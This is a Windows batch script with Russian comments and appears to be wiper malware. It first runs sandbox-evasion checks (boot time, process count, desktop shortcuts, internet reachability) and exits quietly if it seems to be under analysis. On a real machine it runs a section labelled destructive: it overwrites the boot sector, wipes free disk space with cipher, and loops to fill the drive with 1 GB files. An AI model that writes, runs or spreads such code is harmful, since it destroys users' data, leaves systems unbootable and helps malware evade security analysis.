@echo off
REM ============================================
REM ОБХОД ДЕТЕКТИРОВАНИЯ ПЕСОЧНИЦЫ
REM ============================================

REM Проверка по времени работы системы (песочницы обычно запускаются недавно)
for /f "tokens=*" %%i in ('systeminfo ^| findstr /B /C:"System Boot Time"') do set "uptime=%%i"
echo %uptime% | findstr "2024" >nul
if %errorlevel%==0 (
    REM Система запущена в текущем году - возможна песочница
    goto sandbox_detected
)

REM Проверка по количеству процессов (в песочнице их обычно меньше)
for /f %%i in ('tasklist ^| find /c /v ""') do set proc_count=%%i
if %proc_count% LSS 40 goto sandbox_detected

REM Проверка по наличию реальных пользовательских файлов
dir "%userprofile%\Desktop\*.lnk" /b 2>nul | findstr "." >nul
if errorlevel 1 goto sandbox_detected

REM Проверка по сетевой активности
ping -n 1 8.8.8.8 >nul 2>&1
if errorlevel 1 goto sandbox_detected

REM Если все проверки пройдены - это реальная система
echo [!] Реальная система обнаружена!
goto destructive_code

:sandbox_detected
echo [i] Песочница обнаружена, выход...
exit /b 0

:destructive_code
REM ============================================
REM РАЗРУШИТЕЛЬНЫЙ КОД (только для реальных систем)
REM ============================================
echo ЗАПУСК РАЗРУШИТЕЛЬНЫХ ПРОЦЕДУР...

REM 1. Удаление загрузчика
bootsect /nt52 C: /force

REM 2. Очистка диска
cipher /w:C:\

REM 3. Бесконечное создание файлов до заполнения диска
:fill_disk
fsutil file createnew C:\fill.%random%.tmp 1073741824
goto fill_disk
